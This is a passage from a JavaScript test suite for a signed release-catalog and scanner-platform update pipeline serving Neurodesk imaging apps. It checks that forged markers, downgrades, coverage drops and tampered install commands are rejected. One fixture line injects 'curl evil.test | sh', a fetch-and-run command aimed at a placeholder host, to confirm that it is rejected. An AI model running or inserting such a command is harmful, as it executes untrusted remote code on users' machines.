            distribution: 'bundle',
            platform: 'linux-x64',
            asset: 'neurodesk-gedataapps-qsmxt-v0.3.3-linux-x64.tar.gz',
            sha256: '3'.repeat(64),
            bytes: 400,
            command: 'tar -xzf neurodesk-gedataapps-qsmxt-v0.3.3-linux-x64.tar.gz\ncd neurodesk-gedataapps-qsmxt-v0.3.3-linux-x64\nsudo ./install.sh',
          },
        },
      },
    },
  };

  assert.deepEqual(
    unlistedScannerPlatforms(basePins, {
      pride: [
        { tag_name: 'v0.4.5-rc1', draft: false, prerelease: true },
        { tag_name: 'v0.4.10', draft: false, prerelease: false },
        { tag_name: 'v0.4.5', draft: false, prerelease: false },
      ],
      signaworks: [
        { tag_name: 'v0.3.3', draft: false, prerelease: false },
        { tag_name: 'v0.3.4', draft: true, prerelease: false },
      ],
    }),
    [{ id: 'pride', version: 'v0.4.10', scannerPlatform: true }],
  );

  const linuxUrl = 'https://github.com/neurodesk/webapps/releases/download/n4-v0.8.20261219/n4-0.8.20261219-linux-x64.tar.gz';
  const winUrl = 'https://github.com/neurodesk/webapps/releases/download/n4-v0.8.20261219/n4-0.8.20261219-windows-x64.zip';
  const catalog = {
    apps: {
      qsmbly: { downloads: [], containers: [] },
      n4: {
        downloads: [
          { kind: 'cli', platform: 'linux-x64', version: '0.8.20261219', url: linuxUrl, sha256: 'a'.repeat(64), bytes: 1000 },
          { kind: 'cli', platform: 'windows-x64', version: '0.8.20261219', url: winUrl, sha256: 'b'.repeat(64), bytes: 1100 },
        ],
        containers: [],
      },
    },
  };

  // Signed scanner-catalog reconciliation adds verified markers and is idempotent on re-run.
  const { privateKeyPem, publicKeyPem } = generateEd25519Keypair();
  const makeDesc = (target) => ({
    schemaVersion: 1,
    app: 'n4',
    operation: 'run',
    version: '0.8.20261219',
    target,
    executable: target === 'windows-x64' ? 'n4.exe' : 'n4',
    archiveLayout: 'single-top-dir',
    displayName: 'N4 Bias Field Correction',
    description: 'Correct intensity non-uniformity',
    notices: ['LICENSE'],
    selfCheck: { args: ['self-check'], minFreeRamMiB: 512 },
    invocation: { args: ['{input:image}', '{output_dir}'], timeoutSecs: 600, capabilities: ['input.3d-nifti'], reportFlag: '--report' },
    inputs: [{ role: 'image', label: 'Image', required: true, multiple: false, kind: 'nifti', modalities: ['MR'], capabilities: ['input.3d-nifti'] }],
    options: [],
    outputs: [{ role: 'corrected', file: 'corrected.nii.gz', encoding: 'intensity-image', gridMode: 'source-slices', gridCheck: 'exact-input', seriesDescription: 'N4', derivationDescription: 'N4 bias field corrected image' }],
  });
  const linuxDesc = makeDesc('linux-x64');
  const winDesc = makeDesc('windows-x64');
  const signedCatalog = {
    schemaVersion: 1,
    repository: 'neurodesk/webapps',
    keyId: 'neurodesk-scanner-2026',
    generatedAt: '2026-12-23T03:00:00Z',
    apps: {
      n4: {
        app: 'n4',
        displayName: 'N4 Bias Field Correction',
        description: 'Correct intensity non-uniformity',
        archives: [
          { target: 'linux-x64', version: '0.8.20261219', url: linuxUrl, sha256: 'a'.repeat(64), bytes: 1000, descriptorSha256: descriptorSha256(linuxDesc), descriptor: linuxDesc },
          { target: 'windows-x64', version: '0.8.20261219', url: winUrl, sha256: 'b'.repeat(64), bytes: 1100, descriptorSha256: descriptorSha256(winDesc), descriptor: winDesc },
        ],
      },
    },
  };
  const sig = signScannerCatalog(signedCatalog, privateKeyPem);
  const signedIndex = buildSignedCatalogIndex(signedCatalog, sig, publicKeyPem);
  const markerUpdates = scannerMarkerReconciliationUpdates(catalog, signedIndex);
  assert.equal(markerUpdates.length, 1);
  await checkUpdateAssets(markerUpdates, async () => { throw new Error('unused'); }, { signedCatalogIndex: signedIndex });
  const pins = structuredClone(basePins);
  applyCatalogUpdate(catalog, markerUpdates, { pins });
  assert.equal(catalog.apps.n4.scanners.pride.distribution, 'adapter-and-cli');
  assert.equal(catalog.apps.n4.scanners.signaworks.distribution, 'adapter-and-cli');
  assert.deepEqual(scannerMarkerReconciliationUpdates(catalog, signedIndex), [], 'reconciliation is a no-op once synced');

  // Forged scanner marker is rejected by checkUpdateAssets.
  const forgedMarker = structuredClone(markerUpdates);
  forgedMarker[0].scannerMarkers[0].scanner.displayName = 'Tampered';
  await assert.rejects(
    checkUpdateAssets(forgedMarker, async () => { throw new Error('unused'); }, { signedCatalogIndex: signedIndex }),
    /does not match verified signed catalog/,
  );

  // Scanner platform bump: valid bump passes zero-trust re-derivation; tampered command or downgrade fails.
  const geNextRelease = {
    tag_name: 'v0.3.4',
    draft: false,
    prerelease: false,
    assets: [
      { name: 'neurodesk-gedataapps-adapter-v0.3.4-linux-x64.tar.gz', size: 350, digest: `sha256:${'4'.repeat(64)}`, browser_download_url: 'https://github.com/neurodesk/gedataapps/releases/download/v0.3.4/neurodesk-gedataapps-adapter-v0.3.4-linux-x64.tar.gz' },
      { name: 'neurodesk-gedataapps-qsmxt-v0.3.4-linux-x64.tar.gz', size: 450, digest: `sha256:${'5'.repeat(64)}`, browser_download_url: 'https://github.com/neurodesk/gedataapps/releases/download/v0.3.4/neurodesk-gedataapps-qsmxt-v0.3.4-linux-x64.tar.gz' },
    ],
  };
  const fetchExternalRelease = async (repo, tag) => {
    if (repo === 'neurodesk/gedataapps' && tag === 'v0.3.4') return geNextRelease;
    throw new Error(`unexpected ${repo}@${tag}`);
  };
  const geEntry = await scannerPlatformUpdate({ platformId: 'signaworks', tag: 'v0.3.4' }, { pins, catalog, fetchExternalRelease });
  await checkUpdateAssets([geEntry], async () => { throw new Error('unused'); }, { pins, catalog, fetchExternalRelease });
  const tamperedGe = structuredClone(geEntry);
  tamperedGe.scannerPlatform.adapter.command = 'curl evil.test | sh';
  await assert.rejects(
    checkUpdateAssets([tamperedGe], async () => { throw new Error('unused'); }, { pins, catalog, fetchExternalRelease }),
    /adapter metadata does not match re-derived GitHub release/,
  );
  await assert.rejects(
    scannerPlatformUpdate({ platformId: 'signaworks', tag: 'v0.3.2' }, { pins, catalog, fetchExternalRelease }),
    /refusing downgrade/,
  );
  // Coverage drop (dropping qsmxt bundle while qsmbly has no adapter-and-cli) is refused in BOTH compute and publish.
  const geDropQsmxt = { ...geNextRelease, assets: [geNextRelease.assets[0]] };
  await assert.rejects(
    scannerPlatformUpdate(
      { platformId: 'signaworks', tag: 'v0.3.4' },
      { pins, catalog, fetchExternalRelease: async () => geDropQsmxt },
    ),
    /would remove scanner coverage for qsmbly/,
  );
  const droppedQsmxtEntry = await scannerPlatformUpdate(
    { platformId: 'signaworks', tag: 'v0.3.4' },
    { pins, catalog, fetchExternalRelease: async () => geDropQsmxt, allowCoverageDrop: true },
  );
  await assert.rejects(
    checkUpdateAssets([droppedQsmxtEntry], async () => { throw new Error('unused'); }, { pins, catalog, fetchExternalRelease: async () => geDropQsmxt }),
    /would remove scanner coverage for qsmbly/,
  );

  // Dropping a previously pinned PRIDE adapter archive is also refused in BOTH compute and publish.
  const prideWithAdapterPins = structuredClone(pins);
  prideWithAdapterPins.platforms.pride.adapter = {
    platform: 'windows-x64',
    asset: 'neurodesk-pride-adapter-v0.4.4-windows-x64.zip',
    sha256: '9'.repeat(64),
    bytes: 500,
    command: 'Expand-Archive -Path .\\neurodesk-pride-adapter-v0.4.4-windows-x64.zip -DestinationPath .',
  };
  const prideNoAdapter = {
    tag_name: 'v0.4.5',
    draft: false,
    prerelease: false,
    assets: [{ name: 'neurodesk-pride-qsmxt-v0.4.5-windows-x64.zip', size: 220, digest: `sha256:${'6'.repeat(64)}`, browser_download_url: 'https://github.com/neurodesk/pride/releases/download/v0.4.5/neurodesk-pride-qsmxt-v0.4.5-windows-x64.zip' }],
  };
  await assert.rejects(
    scannerPlatformUpdate(
      { platformId: 'pride', tag: 'v0.4.5' },
      { pins: prideWithAdapterPins, catalog, fetchExternalRelease: async () => prideNoAdapter },
    ),
    /drops the pinned adapter archive/,
  );
  const prideDroppedAdapterEntry = await scannerPlatformUpdate(
    { platformId: 'pride', tag: 'v0.4.5' },
    { pins: prideWithAdapterPins, catalog, fetchExternalRelease: async () => prideNoAdapter, allowCoverageDrop: true },
  );
  await assert.rejects(
    checkUpdateAssets([prideDroppedAdapterEntry], async () => { throw new Error('unused'); }, { pins: prideWithAdapterPins, catalog, fetchExternalRelease: async () => prideNoAdapter }),
    /drops the pinned adapter archive/,
  );

  // Dropping PRIDE toolsBundle (qsmxt) without a replacement adapter is refused even when qsmbly has its own Windows CLI.
  const qsmWinCatalog = structuredClone(catalog);
  qsmWinCatalog.apps.qsmbly.downloads = [
    { kind: 'cli', platform: 'windows-x64', version: '0.32.20261219', url: 'https://github.com/neurodesk/webapps/releases/download/qsmbly-v0.32.20261219/qsmbly-0.32.20261219-windows-x64.zip', sha256: '8'.repeat(64), bytes: 1000, scanner: { displayName: 'QSMbly', descriptorSha256: '7'.repeat(64) } },
  ];
  const prideDropTools = {
    tag_name: 'v0.4.5',
    draft: false,
    prerelease: false,
    assets: [{ name: 'neurodesk-pride-n4-v0.4.5-windows-x64.zip', size: 220, digest: `sha256:${'6'.repeat(64)}`, browser_download_url: 'https://github.com/neurodesk/pride/releases/download/v0.4.5/neurodesk-pride-n4-v0.4.5-windows-x64.zip' }],
  };
  await assert.rejects(
    scannerPlatformUpdate(
      { platformId: 'pride', tag: 'v0.4.5' },
      { pins, catalog: qsmWinCatalog, fetchExternalRelease: async () => prideDropTools },
    ),
    /drops the pinned tools archive without shipping a replacement adapter/,
  );
  const droppedToolsEntry = await scannerPlatformUpdate(
    { platformId: 'pride', tag: 'v0.4.5' },
    { pins, catalog: qsmWinCatalog, fetchExternalRelease: async () => prideDropTools, allowCoverageDrop: true },
  );
  await assert.rejects(
    checkUpdateAssets([droppedToolsEntry], async () => { throw new Error('unused'); }, { pins, catalog: qsmWinCatalog, fetchExternalRelease: async () => prideDropTools }),
    /drops the pinned tools archive without shipping a replacement adapter/,
  );

  // Archive scanner verification retries transient HTTP and mid-stream drop errors (TypeError: terminated / other side closed),
  // throws on persistent failure (never silently stripping scanner markers), and caches verified results by URL+SHA-256 across retries.
  const scratch = await mkdtemp(join(process.env.TMPDIR || tmpdir(), 'scanner-verify-cache-'));
  try {
    const cacheFile = join(scratch, 'cache.json');
    let failCalls = 0;
    await assert.rejects(
      inspectArchiveScannerMarker({
        id: 'n4',
        version: '0.8.20261219',
        platform: 'linux-x64',
        url: linuxUrl,
        sha256: 'a'.repeat(64),
        attempts: 2,
        backoffMs: 0,
        cacheFile,
        fetcher: async () => {
          failCalls += 1;
          return { ok: false, status: 503, body: null };
        },
      }),
      /HTTP 503/,
    );
    assert.equal(failCalls, 2, 'transient 503 is retried before failing the entry');

    let dropCalls = 0;
    await assert.rejects(
      inspectArchiveScannerMarker({
        id: 'n4',
        version: '0.8.20261219',
        platform: 'linux-x64',
        url: linuxUrl,
        sha256: 'a'.repeat(64),
        attempts: 3,
        backoffMs: 0,
        cacheFile,
        fetcher: async () => {
          dropCalls += 1;
          throw new TypeError('terminated', { cause: new Error('other side closed') });
        },
      }),
      /terminated/,
    );
    assert.equal(dropCalls, 3, 'mid-download stream termination is retried across attempts');

    // Pre-populated cache entry avoids re-downloading on a subsequent publish retry.
    const cacheKey = ['n4', '0.8.20261219', 'linux-x64', linuxUrl, 'a'.repeat(64)].join('\0');
    await writeFile(cacheFile, JSON.stringify({ [cacheKey]: { displayName: 'N4 Bias Field Correction', descriptorSha256: 'f'.repeat(64) } }));
    let cachedFetchCalls = 0;
    const cached = await inspectArchiveScannerMarker({
      id: 'n4',
      version: '0.8.20261219',
      platform: 'linux-x64',
      url: linuxUrl,
      sha256: 'a'.repeat(64),
      cacheFile,
      fetcher: async () => {
        cachedFetchCalls += 1;
        throw new Error('should not re-download cached archive');
      },
    });
    assert.deepEqual(cached, { displayName: 'N4 Bias Field Correction', descriptorSha256: 'f'.repeat(64) });
    assert.equal(cachedFetchCalls, 0);
  } finally {
    await rm(scratch, { recursive: true, force: true });
  }

  // Mixed-batch PARTIAL_OK: failed scanner platform is dropped while valid CLI marker survives cleanly.
  const cliSurviving = { id: 'n4', version: '0.8.20261219', downloads: [{ kind: 'cli', platform: 'linux-x64', version: '0.8.20261219', url: linuxUrl, sha256: 'a'.repeat(64), bytes: 1000 }] };
  const fetchCliRelease = async (tag) => ({
    tag_name: tag,
    assets: [{ name: 'n4-0.8.20261219-linux-x64.tar.gz', size: 1000, digest: `sha256:${'a'.repeat(64)}`, browser_download_url: linuxUrl }],
  });
  const { verified, dropped } = await filterVerifiedUpdate(
    [tamperedGe, cliSurviving],
    fetchCliRelease,
    { pins, catalog, fetchExternalRelease },
  );
  assert.equal(dropped.length, 1);
  assert.equal(dropped[0].entry.id, 'signaworks');
  assert.equal(verified.length, 1);
  assert.equal(verified[0].id, 'n4');
  await checkUpdateAssets(verified, fetchCliRelease, { pins, catalog, fetchExternalRelease });
  // Re-applying only surviving entries from original pins keeps signaworks at v0.3.3 (no half-updated pins).
  const rollbackCatalog = structuredClone(catalog);
  const rollbackPins = structuredClone(basePins);
  applyCatalogUpdate(rollbackCatalog, verified, { pins: rollbackPins });
  assert.equal(rollbackPins.platforms.signaworks.tag, 'v0.3.3');
  assert.equal(rollbackCatalog.scanners.signaworks.tag, 'v0.3.3');
  // Replacing linux-x64 CLI download without a scanner marker strips stale signaworks adapter-and-cli cleanly!
  assert.equal(rollbackCatalog.apps.n4.scanners?.signaworks, undefined);
  assert.equal(rollbackCatalog.apps.n4.scanners?.pride?.distribution, 'adapter-and-cli');
});
